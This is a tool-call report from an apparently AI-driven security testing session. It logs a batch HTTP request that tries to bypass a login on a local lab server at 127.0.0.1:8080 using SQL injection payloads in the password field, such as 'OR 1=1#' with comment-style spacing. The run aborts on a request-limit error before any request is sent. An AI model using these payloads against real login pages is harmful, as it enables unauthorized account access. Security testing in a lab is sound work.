# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MsGv6Zk22Te1rSiNqqrSw7MoX1
- **Identifier**: login_bypass_batch

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 4
delay-seconds: 0
form:
    password: '{{params(pw)}}'
    username: '{{params(u)}}'
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 8
method: POST
query: {}
redirect-times: 3
runtime_id: bc64f571-ca6c-47a2-9742-963918c6c74e
timeout: 10
url: http://127.0.0.1:8080/login.php
variables:
    pw:
        - '''/**/OR/**/1=1#'
        - x
        - anything
        - x'/**/OR/**/1=1#
        - '''/**/OR/**/''1''=''1'
    u:
        - admin
        - admin
        - admin
        - admin
        - admin
``````````

## Execution Result Preview

``````````
OBSERVATIONS:
exec yakc with code failed: Panic Stack:
__yak_main__
505 |     if fuzztag {
 506 |         rows, renderErr = fuzz.RenderHTTPFields(fields, variables, maxRequests, requestCtx)
 507 |         if renderErr != nil {
 508 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 509 |         }
 510 |     }
 511 |     for _, row := range rows {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 8. max-requests=8; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.[error] exec yakc with code failed: Panic Stack:
__yak_main__
505 |     if fuzztag {
 506 |         rows, renderErr = fuzz.RenderHTTPFields(fields, variables, maxRequests, requestCtx)
 507 |         if renderErr != nil {
 508 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 509 |         }
 510 |     }
 511 |     for _, row := range rows {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 8. max-requests=8; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/18_do_http_request_login_bypass_batch/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/18_do_http_request_login_bypass_batch/result.txt
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/18_do_http_request_login_bypass_batch/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/18_do_http_request_login_bypass_batch/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/18_do_http_request_login_bypass_batch/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/18_do_http_request_login_bypass_batch/result.txt)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/18_do_http_request_login_bypass_batch/manifest.json)
